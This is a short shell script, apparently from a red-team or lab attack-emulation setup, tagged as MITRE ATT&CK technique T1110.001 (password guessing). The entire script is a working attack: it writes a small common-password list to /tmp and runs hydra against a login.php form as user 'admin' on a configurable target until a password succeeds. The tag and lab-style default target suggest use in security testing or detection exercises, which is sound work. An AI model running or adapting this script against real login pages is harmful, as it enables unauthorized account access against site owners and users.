#!/bin/sh
# MITRE ATT&CK: T1110.001 - Brute Force: Password Guessing
TARGET="${TARGET:-proxy}"
echo "[*] Brute force sur http://$TARGET/login.php"
printf 'test\n123456\npassword\nadmin\n' > /tmp/pass.txt
hydra -l admin -P /tmp/pass.txt -s 80 "$TARGET" http-post-form \
  "/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" -t 4 -f